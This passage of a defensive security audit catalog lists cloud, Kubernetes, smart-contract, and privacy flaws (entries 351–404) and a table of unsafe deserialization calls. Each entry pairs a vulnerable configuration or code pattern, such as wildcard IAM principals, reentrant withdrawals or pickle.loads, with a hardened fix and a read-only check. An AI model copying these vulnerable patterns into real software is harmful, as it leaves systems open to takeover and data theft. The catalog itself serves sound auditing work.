> **Defensive Auditing Standard:** Every entry in Part V documents architectural failure modes, unsafe API/configuration sinks paired with hardened replacements, high-level taxonomy classes (capped at 2–3 parent categories), qualitative severity tiers, and read-only verification checks.

---

### DOMAIN 23: Cloud-Native, Kubernetes & Serverless Architecture Flaws (Entries 351-372)

**Domain Quick-Audit Checklist:**
- [ ] Verify IMDSv2 enforcement, strict OIDC/STS trust conditions, and private database endpoints.
- [ ] Audit Kubernetes namespaces for `restricted` Pod Security Standards, default-deny `NetworkPolicy`, and least-privilege RBAC.
- [ ] Confirm immutable `@sha256:` image digests, KMS-encrypted IaC state, and KMS key policy separation of duties.

351. **IAM Role Chaining & Overprivileged Trust Policies** `[HIGH | Privilege Escalation, Broken Access Control]`
    - **Flaw:** Wildcard principals or unconstrained `sts:AssumeRole` permissions enable multi-hop escalation across accounts and administrative roles.
    - **Sink -> Safe Alternative:** `"Principal": {"AWS": "*"}` or `"Action": "sts:AssumeRole", "Resource": "*"` -> Explicit role/account ARNs, `aws:PrincipalOrgID` conditions, and IAM `PermissionsBoundary` caps.
    - **Verify:** `aws iam get-role --role-name <role> --query 'Role.AssumeRolePolicyDocument'`
352. **Cloud Instance Metadata (IMDSv1) Token Exposure** `[HIGH | Information Disclosure, Credential Access]`
    - **Flaw:** Unauthenticated HTTP `GET` access to link-local metadata endpoints lets SSRF bugs or unprivileged processes harvest temporary host credentials.
    - **Sink -> Safe Alternative:** `HttpTokens=optional` (IMDSv1 enabled) -> Enforce `HttpTokens=required` (IMDSv2 session tokens) and `HttpPutResponseHopLimit=1` (or `2` for containerized hops).
    - **Verify:** `aws ec2 describe-instances --query 'Reservations[].Instances[].MetadataOptions'`
353. **Cross-Tenant / Confused-Deputy STS Assumption** `[HIGH | Broken Access Control, Privilege Escalation]`
    - **Flaw:** Multi-tenant SaaS or cross-account trust policies lacking caller-identity conditions allow one tenant to assume roles bound for another.
    - **Sink -> Safe Alternative:** Cross-account trust policy omitting `sts:ExternalId` or `aws:SourceAccount` -> Require unique per-tenant `sts:ExternalId` and `aws:SourceArn` conditions.
    - **Verify:** `aws iam get-role --role-name <cross-acct-role> --query 'Role.AssumeRolePolicyDocument.Statement[].Condition'`
354. **Exposed Storage Buckets & Overly Broad ACLs** `[CRITICAL | Information Disclosure, Security Misconfiguration]`
    - **Flaw:** Missing Public Access Blocks or legacy `AllUsers` / `AuthenticatedUsers` ACL grants expose private cloud object storage to unauthenticated access.
    - **Sink -> Safe Alternative:** `acl = "public-read"` or disabled Public Access Block -> Enable all four `PublicAccessBlock` flags, set `BucketOwnerEnforced`, and deny non-TLS via `aws:SecureTransport=false`.
    - **Verify:** `aws s3api get-public-access-block --bucket <bucket>`
355. **Signed URL Scope & Lifetime Misconfigurations** `[MEDIUM | Broken Access Control, Information Disclosure]`
    - **Flaw:** Excessive URL lifetimes, missing HTTP method locks, or unvalidated upload key prefixes enable stale-link reuse or cross-prefix overwrites.
    - **Sink -> Safe Alternative:** Multi-day pre-signed URLs with unconstrained keys -> Short TTLs (seconds to minutes), exact object-key scoping, signed `Content-Type`/`Content-Length` headers, and prefix validation.
    - **Verify:** `rg -n "getSignedUrl|generate_presigned_url|ExpiresIn" src/`
356. **Kubernetes RBAC Over-Permissioning & Cluster-Admin Sprawl** `[CRITICAL | Privilege Escalation, Broken Access Control]`
    - **Flaw:** Binding `cluster-admin` or granting wildcard `secrets`, `pods/exec`, or `impersonate` verbs to workload service accounts enables full cluster takeover.
    - **Sink -> Safe Alternative:** `ClusterRoleBinding` with `verbs: ["*"]` or mounted default `ServiceAccount` tokens -> Namespace-scoped `Role` with explicit resource names and `automountServiceAccountToken: false`.
    - **Verify:** `kubectl get clusterrolebindings -o json`
357. **Unauthenticated Kubelet & Etcd Exposure** `[CRITICAL | Broken Access Control, Execution]`
    - **Flaw:** Anonymous kubelet API access (`--anonymous-auth=true`) or unauthenticated etcd client listeners allow direct secret extraction and arbitrary pod command execution.
    - **Sink -> Safe Alternative:** Kubelet `--anonymous-auth=true` / `--authorization-mode=AlwaysAllow` -> `--anonymous-auth=false`, `--authorization-mode=Webhook`, and mutual TLS client/peer certificates on etcd.
    - **Verify:** `kubectl get --raw "/api/v1/nodes/<node>/proxy/configz"`
358. **Privileged, `hostPID`, and `hostNetwork` Pod Breakouts** `[CRITICAL | Privilege Escalation, Defense Evasion]`
    - **Flaw:** Workloads configured with `privileged: true`, `hostPID`, `hostIPC`, `hostNetwork`, or broad Linux capabilities bypass container namespace boundaries to access the underlying node.
    - **Sink -> Safe Alternative:** `privileged: true` / `hostPID: true` -> `allowPrivilegeEscalation: false`, `runAsNonRoot: true`, `capabilities.drop: ["ALL"]`, and isolated pod namespaces.
    - **Verify:** `kubectl get pods -A -o jsonpath='{range .items[*]}{.metadata.namespace}/{.metadata.name}{" hostPID="}{.spec.hostPID}{" hostNet="}{.spec.hostNetwork}{"\n"}{end}'`
359. **Missing Pod Security Standards & Seccomp/AppArmor Profiles** `[HIGH | Security Misconfiguration, Privilege Escalation]`
    - **Flaw:** Namespaces lacking Pod Security Admission (`restricted`) enforcement or `RuntimeDefault` seccomp profiles expose node kernels to unnecessary attack-surface syscalls.
    - **Sink -> Safe Alternative:** Unlabeled namespaces / `seccompProfile: Unconfined` -> Enforce `pod-security.kubernetes.io/enforce: restricted` and `seccompProfile.type: RuntimeDefault`.
    - **Verify:** `kubectl get ns --show-labels`
360. **Missing NetworkPolicies Allowing Flat East-West Traversal** `[HIGH | Lateral Movement, Security Misconfiguration]`
    - **Flaw:** Clusters without namespace `NetworkPolicy` isolation permit any compromised pod to reach internal control-plane, admin, and database endpoints across namespaces.
    - **Sink -> Safe Alternative:** Absent `NetworkPolicy` manifests -> Default-deny ingress/egress `NetworkPolicy` per namespace with explicit label and port allowlists.
    - **Verify:** `kubectl get networkpolicy -A`
361. **Admission Controller & Mutating Webhook Bypass Risk** `[HIGH | Defense Evasion, Broken Access Control]`
    - **Flaw:** Policy webhooks set to `failurePolicy: Ignore` or configured with broad namespace exclusions silently allow non-compliant workloads during webhook timeouts or edge deployments.
    - **Sink -> Safe Alternative:** `failurePolicy: Ignore` on security webhooks -> `failurePolicy: Fail`, minimal explicit `namespaceSelector` exclusions, and native `ValidatingAdmissionPolicy` CEL rules.
    - **Verify:** `kubectl get validatingwebhookconfigurations,mutatingwebhookconfigurations -o yaml`
362. **Service Mesh mTLS `PERMISSIVE` Downgrade** `[MEDIUM | Cryptographic Failure, Security Misconfiguration]`
    - **Flaw:** Leaving Istio/Linkerd `PeerAuthentication` in `PERMISSIVE` mode allows unencrypted plaintext HTTP service-to-service traffic alongside mTLS connections.
    - **Sink -> Safe Alternative:** `mtls.mode: PERMISSIVE` -> Enforce `mtls.mode: STRICT` globally with scoped, time-bound migration exceptions.
    - **Verify:** `kubectl get peerauthentication -A -o yaml`
363. **Exposed Container Socket Mounts** `[CRITICAL | Privilege Escalation, Execution]`
    - **Flaw:** Mounting `/var/run/docker.sock`, `containerd.sock`, or `crio.sock` inside pods grants host-equivalent container daemon control and root filesystem access.
    - **Sink -> Safe Alternative:** `hostPath` mount of runtime sockets -> Remove socket mounts; use rootless image builders (Kaniko/BuildKit rootless) or read-only metrics collectors.
    - **Verify:** `kubectl get pods -A -o jsonpath='{range .items[*]}{.metadata.name}{": "}{.spec.volumes[*].hostPath.path}{"\n"}{end}'`
364. **Unverified Image Tags & Mutable Manifests** `[HIGH | Supply Chain Compromise, Tampering]`
    - **Flaw:** Referencing mutable `:latest` or floating tags without cryptographic digest pinning or signature attestation lets upstream registry compromises alter runtime code silently.
    - **Sink -> Safe Alternative:** `image: registry/service:latest` -> Immutable `@sha256:<digest>` pinning paired with Cosign/Sigstore admission verification.
    - **Verify:** `kubectl get pods -A -o jsonpath='{range .items[*].spec.containers[*]}{.image}{"\n"}{end}'`
365. **Serverless Event Source Trust Flaws & IAM Over-Scoping** `[HIGH | Broken Access Control, Privilege Escalation]`
    - **Flaw:** Shared execution roles across serverless functions or unverified event triggers (SQS, Pub/Sub, EventBridge, API Gateway) widen blast radius and allow unauthorized invocation.
    - **Sink -> Safe Alternative:** Shared wildcard execution role -> Dedicated per-function least-privilege IAM role, strict `aws:SourceArn` resource policies, and schema validation on event envelopes.
    - **Verify:** `aws lambda get-policy --function-name <fn>`
366. **Serverless `/tmp` Reuse Across Warm Invocations** `[MEDIUM | Information Disclosure, Security Misconfiguration]`
    - **Flaw:** Warm execution environments retain `/tmp` files and module-level globals between requests, risking cross-request or cross-tenant data leakage.
    - **Sink -> Safe Alternative:** Fixed `/tmp/cache.dat` filenames or global request caches -> Per-invocation UUID temp paths purged in `finally` blocks and stateless handler state.
    - **Verify:** `rg -n "/tmp/" src/` for deterministic paths or missing cleanup.
367. **Terraform / Pulumi Plaintext Secret Exposure in Remote State** `[CRITICAL | Information Disclosure, Credential Access]`
    - **Flaw:** Infrastructure-as-Code state files persist managed database passwords, private keys, and tokens in readable JSON unless protected by state encryption and write-only secrets.
    - **Sink -> Safe Alternative:** Plaintext secret variables written to unencrypted state -> `ephemeral` write-only attributes or Secret Manager runtime lookups, KMS-encrypted backends, and locked state bucket ACLs.
    - **Verify:** `rg -n "backend\s+\"(s3|gcs|azurerm)\"|encrypt\s*=" *.tf`
368. **Helm / Kustomize Untrusted Template Injection** `[HIGH | Injection, Supply Chain Compromise]`
    - **Flaw:** Unsanitized CI inputs passed into Helm templates or unpinned remote Kustomize bases allow arbitrary Kubernetes manifest injection or hook alteration.
    - **Sink -> Safe Alternative:** Unvalidated `values.yaml` inputs or unpinned remote HTTP bases -> Enforce `values.schema.json`, pin OCI chart digests, disable unsafe external base fetches, and run `helm lint`.
    - **Verify:** `rg -n "https?://" kustomization.yaml` and inspect `values.schema.json`.
369. **Cross-Cloud Federation Claim Confusion** `[HIGH | Broken Access Control, Privilege Escalation]`
    - **Flaw:** OIDC Workload Identity trust policies filtering solely on issuer or `aud` without constraining `sub`, repository owner, or environment allow unauthorized external pipelines to mint cloud credentials.
    - **Sink -> Safe Alternative:** Wildcard `sub` claims in IAM/Workload Identity Provider conditions -> Require exact `org/repo`, protected branch/environment claim checks, and pinned `aud`.
    - **Verify:** `aws iam list-open-id-connect-providers` and inspect provider role trust `Condition` blocks.
370. **Secrets Embedded in Kubernetes ConfigMaps & Environment Variables** `[MEDIUM | Information Disclosure, Credential Access]`
    - **Flaw:** Storing secrets inside `ConfigMap` keys or plaintext pod `env` exposes credentials in cluster read-only views, process inspection, and crash diagnostics.
    - **Sink -> Safe Alternative:** `ConfigMap` or `env[].value` credentials -> External Secrets Operator / Secrets Store CSI Driver mounted as in-memory `tmpfs` volumes with KMS etcd encryption at rest.
    - **Verify:** `kubectl get configmaps -A -o name` and audit `env` secret references via `kubectl get pods -A`.
371. **KMS Key Policy Overly Permissive Principals** `[HIGH | Cryptographic Failure, Broken Access Control]`
    - **Flaw:** KMS key policies granting `"kms:*"` or unrestricted `"kms:Decrypt"` across broad principals let unintended accounts or roles decrypt sensitive volumes and backups.
    - **Sink -> Safe Alternative:** `"Action": "kms:*"` with broad principal wildcards -> Split key-admin and crypto-use statements, restrict `kms:Decrypt` with `kms:ViaService` and encryption-context conditions.
    - **Verify:** `aws kms get-key-policy --key-id <key-id> --policy-name default`
372. **Managed Database Public Endpoint Without IAM/mTLS Auth** `[CRITICAL | Security Misconfiguration, Broken Access Control]`
    - **Flaw:** Managed RDS, Cloud SQL, or Azure DB instances exposed on public IPs with broad firewall rules and static passwords bypass network segmentation and strong identity controls.
    - **Sink -> Safe Alternative:** `PubliclyAccessible: true` with `0.0.0.0/0` ingress -> Private VPC/PrivateLink endpoints, enforced TLS + IAM/mTLS database authentication, and strict security group allowlists.
    - **Verify:** `aws rds describe-db-instances --query 'DBInstances[].{ID:DBInstanceIdentifier,Public:PubliclyAccessible,IAM:IAMDatabaseAuthenticationEnabled}'`

---

### DOMAIN 24: Blockchain, Smart Contracts & Web3 DeFi Flaws (Entries 373-390)

**Domain Quick-Audit Checklist:**
- [ ] Verify Checks-Effects-Interactions ordering, `ReentrancyGuard`, and read-only reentrancy protections across external calls.
- [ ] Confirm TWAP/decentralized oracle usage with staleness checks, snapshot-based governance (`getPastVotes`), and EIP-712 replay protection.
- [ ] Validate proxy storage slot compatibility (`_disableInitializers()`), rounding direction invariants, and browser wallet key encryption.

373. **Single- & Cross-Function Reentrancy on State Transitions** `[CRITICAL | Insecure Design, Business Logic]`
    - **Flaw:** Making external ETH or token calls before updating internal balance state permits re-entering callers to repeat withdrawals or state mutations against stale balances.
    - **Sink -> Safe Alternative:** `msg.sender.call{value: bal}(""); balances[msg.sender] = 0;` -> Checks-Effects-Interactions (decrement state prior to external calls) combined with `ReentrancyGuard` (`nonReentrant`).
    - **Verify:** `slither . --detect reentrancy-eth,reentrancy-no-eth`
374. **Cross-Contract & Read-Only View-State Reentrancy** `[HIGH | Insecure Design, State Desynchronization]`
    - **Flaw:** Downstream protocols querying a pool's `view` share-price or virtual-price helper during an in-flight callback observe temporarily inflated invariants before state finalizes.
    - **Sink -> Safe Alternative:** Unprotected `view` pricing functions queried by external lending contracts -> Expose lock-state checks or update accounting invariants strictly prior to any external hook.
    - **Verify:** `slither . --detect reentrancy-benign` and audit external integrations reading pool `view` pricing getters.
375. **Flash Loan Spot-Price Oracle Manipulation** `[CRITICAL | Business Logic, Insecure Design]`
    - **Flaw:** Deriving collateral valuation or swap rates from instantaneous AMM reserves (`getReserves()`) allows single-transaction price distortion using uncollateralized flash loans.
    - **Sink -> Safe Alternative:** Instantaneous `reserve0 / reserve1` price reads -> Time-Weighted Average Price (TWAP) windows or Chainlink feeds enforcing `updatedAt` staleness and L2 sequencer-uptime checks.
    - **Verify:** `rg -n "getReserves|slot0|latestRoundData" contracts/`
376. **Transaction Ordering Dependence & MEV Sandwich Exposure** `[HIGH | Business Logic, State Desynchronization]`
    - **Flaw:** Submitting swaps or liquidations without minimum output bounds (`amountOutMin = 0`) or strict deadlines leaves users exposed to mempool reordering and adverse slippage.
    - **Sink -> Safe Alternative:** `swap(..., amountOutMin = 0, deadline = type(uint256).max)` -> Require bounded slippage parameters, short execution deadlines, commit-reveal flows, or private RPC submission.
    - **Verify:** `rg -n "amountOutMin|minReturn|deadline" contracts/`
377. **Pre-0.8 Solidity Integer Overflow/Underflow & `unchecked` Wrap-Around** `[HIGH | Arithmetic Error, Business Logic]`
    - **Flaw:** Arithmetic in Solidity `<0.8.0` without `SafeMath`, or inside `0.8+` `unchecked { ... }` blocks, wraps silently on overflow or underflow.
    - **Sink -> Safe Alternative:** `pragma solidity ^0.7.x` raw math or business logic inside `unchecked` -> Compile with Solidity `>=0.8.20`, restrict `unchecked` to bounded loop increments, and use `SafeCast`.
    - **Verify:** `rg -n "pragma solidity|unchecked\s*\{" contracts/`
378. **Precision Loss & Rounding Direction Errors** `[MEDIUM | Arithmetic Error, Business Logic]`
    - **Flaw:** Dividing before multiplying or rounding share/asset conversions in the user's favor gradually drains protocol vault collateral or breaks first-depositor inflation invariants.
    - **Sink -> Safe Alternative:** `(amount / totalAssets) * totalShares` -> Multiply before dividing via full-precision `mulDiv`, round strictly against the user, and guard vault initialization with dead shares/virtual offsets.
    - **Verify:** `rg -n "mulDiv|totalSupply|totalAssets" contracts/` and run Foundry invariant tests.
379. **`delegatecall` Storage Layout Collisions** `[CRITICAL | Privilege Escalation, State Desynchronization]`
    - **Flaw:** Mismatched variable ordering across proxy and implementation contracts—or `delegatecall` to mutable addresses—overwrites critical admin and implementation storage slots.
    - **Sink -> Safe Alternative:** Unstructured storage declarations across upgrades -> Standard EIP-1967 storage slots, `__gap` placeholders in upgradeable base contracts, and OpenZeppelin storage layout checks.
    - **Verify:** Run upgrade-safety validation (`validateUpgrade`) against previous implementation artifacts.
380. **Uninitialized UUPS / Transparent Proxy Implementation Contracts** `[CRITICAL | Broken Access Control, Privilege Escalation]`
    - **Flaw:** Deploying an upgradeable logic contract whose `initialize()` function remains callable directly lets an unauthorized actor claim ownership of the implementation contract.
    - **Sink -> Safe Alternative:** Upgradeable base lacking constructor lock -> Call `_disableInitializers()` inside the implementation `constructor()` and guard setup with `initializer`.
    - **Verify:** `rg -n "_disableInitializers|initializer" contracts/`
381. **`tx.origin` Authorization Confusion** `[HIGH | Broken Access Control]`
    - **Flaw:** Relying on `tx.origin` for access control trusts any intermediary contract invoked by a privileged externally owned account.
    - **Sink -> Safe Alternative:** `require(tx.origin == owner)` -> `require(msg.sender == owner)` via OpenZeppelin `Ownable` or `AccessControl`.
    - **Verify:** `slither . --detect tx-origin`
382. **Unchecked Low-Level Call Return Values** `[HIGH | Error Handling, Business Logic]`
    - **Flaw:** Ignoring boolean return values from `.call()`, `.send()`, or non-compliant ERC-20 `transfer()` permits silent transfer failures without reverting state updates.
    - **Sink -> Safe Alternative:** Unchecked `addr.send(val)` or `IERC20(t).transfer(to, amt)` -> Wrap ERC-20 calls with `SafeERC20` and assert `require(success)` on low-level `.call`.
    - **Verify:** `slither . --detect unchecked-lowlevel,unchecked-send,unchecked-transfer`
383. **Weak Randomness from Block Timestamps or Hashes** `[HIGH | Cryptographic Failure, Insecure Design]`
    - **Flaw:** Computing randomness from `block.timestamp`, `blockhash`, or `block.prevrandao` lets block proposers predict or selectively withhold outcomes.
    - **Sink -> Safe Alternative:** `keccak256(abi.encodePacked(block.timestamp, msg.sender))` -> Chainlink VRF or multi-party commit-reveal randomness protocols.
    - **Verify:** `rg -n "block\.(timestamp|number|prevrandao)|blockhash" contracts/`
384. **Forced ETH Balance Manipulation Breaking Strict `balance ==` Invariants** `[MEDIUM | Business Logic, Insecure Design]`
    - **Flaw:** Contract invariants checking `address(this).balance == accountedDeposits` break irreversibly when ETH is forcibly credited via `selfdestruct` or block rewards.
    - **Sink -> Safe Alternative:** `require(address(this).balance == totalPool)` -> Track deposits using dedicated internal accounting variables and `>=` assertions.
    - **Verify:** `rg -n "address\(this\)\.balance\s*==" contracts/`
385. **ERC-20 `approve` Allowance Race Condition** `[MEDIUM | State Desynchronization, Broken Access Control]`
    - **Flaw:** Changing a spender allowance directly via `approve(spender, newAmount)` allows spending both the previous and newly approved allowances across transaction ordering.
    - **Sink -> Safe Alternative:** Non-zero `approve(spender, newAmount)` updates -> Use `safeIncreaseAllowance` / `safeDecreaseAllowance`, or reset allowance to `0` prior to updating, or adopt EIP-2612 permits.
    - **Verify:** `rg -n "\.approve\(" contracts/ src/`
386. **ECDSA Signature Malleability, `ecrecover` Zero-Address & Missing EIP-712 Nonces** `[HIGH | Cryptographic Failure, Broken Access Control]`
    - **Flaw:** Raw `ecrecover()` returns `address(0)` on invalid signatures, accepts malleable `(s, v)` pairs, and allows replay when nonces or `chainId` domain separators are absent.
    - **Sink -> Safe Alternative:** `ecrecover(hash, v, r, s) == signer` -> OpenZeppelin `ECDSA.recover` / `SignatureChecker`, EIP-712 domain binding (`chainId`, `verifyingContract`), and monotonic per-signer nonces.
    - **Verify:** `rg -n "ecrecover\(" contracts/`
387. **Cross-Chain Bridge Signature & Proof Replay Flaws** `[CRITICAL | Broken Access Control, Cryptographic Failure]`
    - **Flaw:** Bridge verifiers lacking source/destination chain IDs, unique nonces, or finalized Merkle/ZK root checks enable cross-chain message replay or premature execution.
    - **Sink -> Safe Alternative:** Unscoped `(recipient, amount)` relay attestations -> Bind `(srcChainId, dstChainId, bridgeContract, nonce)` into message digests, verify canonical finality, and mark consumed nonces atomically.
    - **Verify:** Audit message-digest encoding and `consumedMessages` replay mappings across bridge contracts.
388. **Governance Flash-Vote & Quorum Manipulation** `[CRITICAL | Business Logic, Broken Access Control]`
    - **Flaw:** Measuring voting power from live token balances permits flash-borrowed governance tokens to sway proposals and execute treasury actions within a single block.
    - **Sink -> Safe Alternative:** Live `token.balanceOf(voter)` checks -> Checkpoint voting (`ERC20Votes.getPastVotes` at `proposalSnapshot`), mandatory `TimelockController` execution delays, and quorum floors.
    - **Verify:** `rg -n "getPastVotes|getVotes|Timelock" contracts/`
389. **Off-Chain NFT Metadata URI Mutability & Centralization** `[MEDIUM | Tampering, Supply Chain Compromise]`
    - **Flaw:** Mutable `baseURI` setters or centralized HTTP metadata servers allow post-mint content substitution or link rot.
    - **Sink -> Safe Alternative:** Unhashed centralized `https://` `tokenURI` endpoints -> Immutable content-addressed storage (`ipfs://<CID>` / Arweave) with renounced or timelocked URI setters.
    - **Verify:** `rg -n "setBaseURI|_baseURI|tokenURI" contracts/`
390. **Weak Randomness or Plaintext Key Caching in Web3 Browser Extensions** `[CRITICAL | Cryptographic Failure, Credential Access]`
    - **Flaw:** Browser wallet extensions generating entropy with weak PRNGs or persisting unlocked keys in `localStorage` or unencrypted extension storage expose seed phrases to local inspection.
    - **Sink -> Safe Alternative:** `Math.random()` / unencrypted `chrome.storage.local` -> `crypto.getRandomValues()` CSPRNG, Argon2id/PBKDF2 + AES-GCM encrypted vaults, strict lock timeouts, and explicit buffer clearing.
    - **Verify:** `rg -n "Math\.random|localStorage|chrome\.storage" extension/`

---

### DOMAIN 25: Privacy, Data Protection & Regulatory Governance Flaws (Entries 391-404)

**Domain Quick-Audit Checklist:**
- [ ] Audit structured loggers, crash reporters, and DOM session-replay SDKs for PII/PHI and credential masking.
- [ ] Verify automated GDPR/CCPA erasure propagation across primary stores, search indexes, caches, and backups, plus enforced TTLs.
- [ ] Confirm EXIF scrubbing on user media uploads, strict cross-border data routing, and differential-privacy budget accounting.

391. **PII / PHI Exposure in Structured & Unstructured Application Logs & Crash Dumps** `[HIGH | Information Disclosure, Privacy Violation]`
    - **Flaw:** Logging unredacted request payloads, exception stack locals, or user objects persists regulated identifiers in shared log aggregators and crash dumps.
    - **Sink -> Safe Alternative:** `logger.info("User payload", req.body)` -> Field-level allowlist serializers, automatic redaction filters (`***`), and sanitized error correlation IDs.
    - **Verify:** `rg -n "logger\.(info|debug|error)\(.*(body|user|token|ssn|email)" src/`
392. **Sensitive Tokens Leaked in URL Query Strings & HTTP `Referer` Headers** `[HIGH | Information Disclosure, Credential Access]`
    - **Flaw:** Placing session IDs, password-reset tokens, or PII inside GET query parameters leaks secrets into browser history, proxy access logs, and outbound `Referer` headers.
    - **Sink -> Safe Alternative:** `/reset?token=...` with default `Referrer-Policy` -> Deliver secrets via POST bodies or `Authorization` headers, use opaque short-lived references, and enforce `Referrer-Policy: strict-origin-when-cross-origin` or `no-referrer`.
    - **Verify:** `rg -n "Referrer-Policy|query\.(token|code|secret|ssn)" src/ config/`
393. **Differential Privacy Budget Exhaustion Enabling Record Reconstruction** `[HIGH | Privacy Violation, Information Disclosure]`
    - **Flaw:** Analytic query APIs applying differential privacy without enforcing cumulative per-analyst privacy budget ($\epsilon$) caps allow repeated queries to cancel out added statistical noise.
    - **Sink -> Safe Alternative:** Stateless per-query Laplace/Gaussian noise without ledger -> Track cumulative privacy loss budget ($\epsilon, \delta$) per user/dataset and reject queries once budget depletes.
    - **Verify:** Inspect analytics query gateway for persistent privacy-budget ledger enforcement and maximum query rate limits.
394. **Membership Inference on ML Models** `[MEDIUM | Privacy Violation, Information Disclosure]`
    - **Flaw:** Models overfitting training samples and returning high-precision raw confidence scores let external callers distinguish whether specific individuals appeared in the training corpus.
    - **Sink -> Safe Alternative:** Raw uncalibrated logits/probability vectors -> Regularization / DP-SGD training, top-$k$ label truncation, confidence rounding, and query throttling.
    - **Verify:** Review inference API serializers for raw confidence vector exposure and check model training configs for DP/regularization controls.
395. **Unlawful Cross-Border Data Residency Transfers** `[HIGH | Privacy Violation, Security Misconfiguration]`
    - **Flaw:** Multi-region replication, CDN edge caching, or third-party telemetry pipelines copy regulated regional user records outside authorized sovereign boundaries.
    - **Sink -> Safe Alternative:** Global multi-region replication without geo-fencing -> Pin storage buckets, DB replicas, and log sinks to compliant regional boundaries via Organization Policy / SCP geo-restrictions.
    - **Verify:** Inspect cloud Org Policies (`constraints/gcp.resourceLocations` or AWS SCP `aws:RequestedRegion`) and data-pipeline egress targets.
396. **Consent-Banner Dark Patterns & Tracking Despite Opt-Out** `[MEDIUM | Privacy Violation, Broken Access Control]`
    - **Flaw:** Analytics tags or third-party pixels execute prior to affirmative user consent or disregard opt-out / Global Privacy Control (`Sec-GPC: 1`) signals.
    - **Sink -> Safe Alternative:** Unconditional tag manager initialization -> Gate non-essential trackers strictly behind server/client consent state and honor `Sec-GPC: 1` headers before script loading.
    - **Verify:** Inspect client initialization bundles and network trace rules under clean-session and `Sec-GPC: 1` configurations.
397. **Incomplete Soft-Delete Failing GDPR Right-to-Erasure Across Backups & Caches** `[HIGH | Privacy Violation, State Desynchronization]`
    - **Flaw:** Marking `deleted_at` in the primary database leaves personal data intact in Redis caches, search indexes, analytics lakes, and immutable snapshots.
    - **Sink -> Safe Alternative:** `UPDATE users SET deleted_at = NOW()` alone -> Event-driven cascading erasure across caches/search/warehouses and cryptographic erasure (per-tenant/per-user DEK destruction) for immutable backups.
    - **Verify:** Audit deletion workflows (`rg -n "deleted_at|softDelete" src/`) for downstream cache/search/lake purge hooks.
398. **Auxiliary Dataset Linkage De-Anonymization** `[MEDIUM | Privacy Violation, Information Disclosure]`
    - **Flaw:** Publishing datasets stripped only of direct identifiers (`name`, `email`) while retaining high-cardinality quasi-identifiers (ZIP, birth date, timestamp) enables linkage re-identification against public datasets.
    - **Sink -> Safe Alternative:** Naive column removal -> Enforce $k$-anonymity, $l$-diversity, generalization/bucketing of quasi-identifiers, and synthetic/aggregated release controls.
    - **Verify:** Audit anonymization pipelines for quasi-identifier suppression, date/geo coarsening, and $k$-threshold verification tests.
399. **Unstripped EXIF GPS & Device Metadata on User Media Uploads** `[MEDIUM | Information Disclosure, Privacy Violation]`
    - **Flaw:** Serving uploaded JPEG/PNG/HEIC/PDF files verbatim exposes embedded GPS coordinates, camera serial numbers, and author metadata to other users.
    - **Sink -> Safe Alternative:** Direct object-store pass-through of user images -> Re-encode/strip metadata server-side (e.g., `libvips` / `sharp` without `.withMetadata()`, Pillow image copy, or `exiftool -all=`) before storage.
    - **Verify:** `rg -n "withMetadata|sharp\(|Image\.open" src/` and inspect uploaded media headers in staging with `exiftool`.
400. **Cross-Site Browser, Canvas & Font Fingerprinting** `[LOW | Privacy Violation]`
    - **Flaw:** Scripts probing WebGL, AudioContext, Canvas rendering, and enumerated font metrics generate persistent cross-site tracking identifiers bypassing cookie controls.
    - **Sink -> Safe Alternative:** Unnecessary device-entropy collection SDKs -> Minimize client telemetry attributes to coarse capability flags and apply `Permissions-Policy` restrictions on high-entropy APIs.
    - **Verify:** Audit third-party scripts and `Permissions-Policy` HTTP response headers.
401. **Inference Side-Channels Over Encrypted Search Indexes** `[MEDIUM | Cryptographic Failure, Privacy Violation]`
    - **Flaw:** Deterministic or order-preserving encryption (OPE) on searchable database columns reveals frequency distributions, equality patterns, and relative ordering even when ciphertext is stored.
    - **Sink -> Safe Alternative:** Deterministic/OPE column encryption -> Randomized AEAD encryption (`AES-GCM`) paired with keyed blind-index HMAC tokens with padded bucketing or oblivious search designs.
    - **Verify:** `rg -n "deterministic|OPE|orderPreserving|AES.*ECB" src/ config/`
402. **Unencrypted Database Snapshots & Offsite Backups** `[HIGH | Cryptographic Failure, Information Disclosure]`
    - **Flaw:** Disabling KMS encryption on automated DB snapshots, WAL archives, or cross-account backup copies exposes full historical datasets if storage permissions drift.
    - **Sink -> Safe Alternative:** `StorageEncrypted: false` or default unencrypted export buckets -> Enforce organization-wide KMS CMK encryption on all snapshots, exports, and replication buckets.
    - **Verify:** `aws rds describe-db-snapshots --query 'DBSnapshots[].{ID:DBSnapshotIdentifier,Encrypted:Encrypted}'`
403. **Excessive Telemetry & Session-Replay DOM Recording Capturing Secrets** `[HIGH | Information Disclosure, Credential Access]`
    - **Flaw:** Frontend session-replay SDKs configured with broad DOM capture record password inputs, MFA codes, payment fields, and sensitive account views into third-party SaaS dashboards.
    - **Sink -> Safe Alternative:** Default DOM recording without masking -> Enable strict privacy-by-default masking (`maskAllInputs: true`, `blockClass` on sensitive containers) and strip PII before ingestion.
    - **Verify:** `rg -n "maskAllInputs|maskTextSelector|blockClass" src/` across telemetry/replay SDK initialization configs.
404. **Missing Data Retention TTL Enforcement** `[MEDIUM | Privacy Violation, Security Misconfiguration]`
    - **Flaw:** Accumulating logs, session records, and inactive user profiles indefinitely without automated Time-To-Live (TTL) expiry expands regulatory liability and breach blast radius.
    - **Sink -> Safe Alternative:** Unbounded append-only tables and buckets -> Configure database partition retention, S3/GCS lifecycle expiration rules, and scheduled purge jobs audited for completion.
    - **Verify:** `aws s3api get-bucket-lifecycle-configuration --bucket <bucket>` and inspect DB/log retention policies.

---

### DOMAIN 26: Programming Language Runtime, Type-System & Framework Internals (Entries 405-426)

**Domain Quick-Audit Checklist:**
- [ ] Audit deserialization, reflection, and recursive object-merge helpers for prototype/class pollution and gadget sinks.
- [ ] Verify constant-time secret checks, safe numeric conversions, and framework middleware path canonicalization.
- [ ] Inspect FFI (`JNI`/`CGo`/`CFFI`), WebAssembly host imports, and async event-loop/TOCTOU boundaries for isolation gaps.

| Language / Runtime | Unsafe Deserialization / Dynamic Sink | Safe Alternative |
| :--- | :--- | :--- |
| Java (JVM) | `ObjectInputStream.readObject()` | JSON (`Jackson` without default typing) or strict `ObjectInputFilter` |
| .NET | `BinaryFormatter`, `TypeNameHandling.All` | `System.Text.Json` with strict DTO types |
| Python | `pickle.loads()`, `yaml.load()` | `json.loads()`, `yaml.safe_load()` |
| Ruby / PHP | `Marshal.load()`, `unserialize()` | `JSON.parse()`, `json_decode()` |
| BEAM (Elixir/Erlang) | `:erlang.binary_to_term(bin)` | `:erlang.binary_to_term(bin, [:safe])` or JSON/MessagePack |
| R / Apex | `readRDS()`, `Serialization.deserialize()` | Explicit schema parsers (`jsonlite`, typed JSON DTOs) |

